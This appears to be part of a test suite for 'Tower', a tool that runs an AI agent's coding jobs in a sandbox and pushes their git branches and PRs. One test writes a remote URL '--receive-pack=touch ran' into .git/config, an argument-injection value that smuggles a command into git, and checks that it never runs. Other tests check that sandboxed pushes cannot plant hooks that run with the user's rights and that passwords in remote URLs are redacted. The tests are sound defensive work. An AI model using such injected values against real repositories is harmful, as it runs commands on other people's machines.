  assert.deepEqual([at(remote, 'my-job'), at(remote, '--force')], ['', ''])

  // Git takes the address of a remote as it stands, also when it reads like a flag that names a program to run.
  const { pc: other, start: begin } = withRemote()
  git(other.project, 'remote', 'remove', 'origin')
  appendFileSync(join(other.project, '.git/config'), '[remote "origin"]\n\turl = --receive-pack=touch ran\n')
  assert.equal((await begin()).err, '')
  assert.match(brief(other), /Nothing is pushed for this job/)
  assert.equal(existsSync(join(other.project, 'ran')), false)
})

test('a step that fails is one plain line, and the work stays where it is', async () => {
  const { pc, remote, tree, isDone, start, commit, review, push } = withRemote()
  const away = join(pc.root, 'away')
  // The remote does not answer, like without a network: the job starts from what is here.
  renameSync(remote, away)
  const { out, code } = await start()
  const notice = await commandAnswer('<output-file>job.output</output-file>', async () => out + '\nmy-job: done')
  assert.match(notice, /Could not get the newest code \(.+\), so it builds on what this computer has\./)
  assert.deepEqual([code, git(tree, 'rev-parse', 'HEAD')], [0, at(pc.project, 'main')])
  const made = commit()
  isDone()
  await review()
  const failed = await push()
  assert.deepEqual([failed.out, failed.err.split('\n').length], ['', 1])
  assert.match(failed.err, /^tower: .*web\.git/)
  assert.equal(git(tree, 'rev-parse', 'HEAD'), made)

  // GitHub says no to the PR: the branch is there, and asking again only opens the PR.
  renameSync(away, remote)
  isDone('No problems found.', { 'gh open': { err: 'gh: Validation Failed (HTTP 422)', code: 1 } })
  assert.equal(
    (await push()).out,
    'Tower pushed its branch my-job, but could not open the PR: gh: Validation Failed (HTTP 422). To try again: push my-job',
  )
  assert.equal(at(remote, 'my-job'), made)
  isDone()
  assert.equal((await push()).out, `Tower pushed its branch my-job. PR: ${PR}`)
})

test('a remote that is a folder here gets the branch in the sandbox, and no PR, also when its path reads like GitHub', async () => {
  const { pc, tree, isDone, start, commit, review, push } = withRemote()
  // In the project, where Astra writes freely: so the folder's own hooks are Astra's too.
  const plain = makeFolder(pc.project, 'github.com/me/web')
  git(plain, 'init', '-q', '--bare', '-b', 'main')
  plant(pc, join(plain, 'hooks'), 'post-receive')
  writeFileSync(join(pc.project, '.git/info/exclude'), 'github.com\n')
  git(pc.project, 'remote', 'set-url', 'origin', 'github.com/me/web')
  // It has a newer commit than this computer. Git is not sent there for it with your rights: the job builds on what is here.
  git(pc.project, 'push', '-q', plain, 'main')
  const other = makeFolder(pc.root, 'other')
  git(pc.root, 'clone', '-q', plain, other)
  git(other, 'commit', '-q', '--allow-empty', '-m', 'newer')
  git(other, 'push', '-q', 'origin', 'HEAD:main')
  assert.match(
    (await start()).out,
    /\ntower: Its remote is a folder on this computer, so Tower did not fetch from it, and the job builds on what this computer has\.$/m,
  )
  assert.equal(git(tree, 'rev-parse', 'HEAD'), git(pc.project, 'rev-parse', 'main'))
  const made = commit()
  isDone()
  await review()
  assert.equal((await push()).out, 'Tower pushed its branch my-job. Its remote is not on GitHub, so there is no PR.')
  assert.deepEqual([at(plain, 'my-job'), toGitHub(pc), runs(pc, 'post-receive')], [made, [], ['yes']])
  // With the rights of the job and no more. A hook that the job left in the project runs in that push too, and the remote's folder
  // is not opened for it: so it cannot leave a hook there that runs later with your rights.
  const sent = inSandbox(pc).findLast(call => call.args.includes('--porcelain'))!
  assert.deepEqual(
    sent.args
      .slice(0, sent.args.indexOf('--'))
      .join('\n')
      .match(/"[^"]+"="write"/g),
    ['"."="write"'],
  )
})

test('a job from before Tower made the branches goes on as it did', async () => {
  const { pc, tree, isDone, start, review, push } = withRemote()
  await start()
  const file = join(pc.root, '.cache/control-tower/astra/my-job.json')
  const { branch, ...old } = JSON.parse(readFileSync(file, 'utf8'))
  writeFileSync(file, JSON.stringify(old))
  writeFileSync(join(tree, 'new.js'), '')
  isDone()
  assert.equal((await review()).out, 'No problems found.')
  assert.match(
    pc.calls().find(call => call.args[0] === '-p')!.input,
    /\nTHE CHANGE:\nNew files that are not in git yet:\nnew\.js$/,
  )
  assert.match((await push()).err, /^tower: my-job has no branch that Tower pushes$/)
  assert.match((await pc.tower(['resume', 'my-job'], 'Go on')).out, /my-job goes on/)
  assert.equal(JSON.parse(readFileSync(file, 'utf8')).branch, undefined)
})

test('a password in the address of a remote is not shown when git fails without a word', async () => {
  const { slowGit } = await import('../src/project.ts')
  const { ok, err } = await slowGit('-c', 'alias.quiet=!false', 'quiet', 'https://me:secret@example.com/x.git')
  assert.ok(!ok && err.includes('//example.com/x.git') && !err.includes('secret'), err)
})
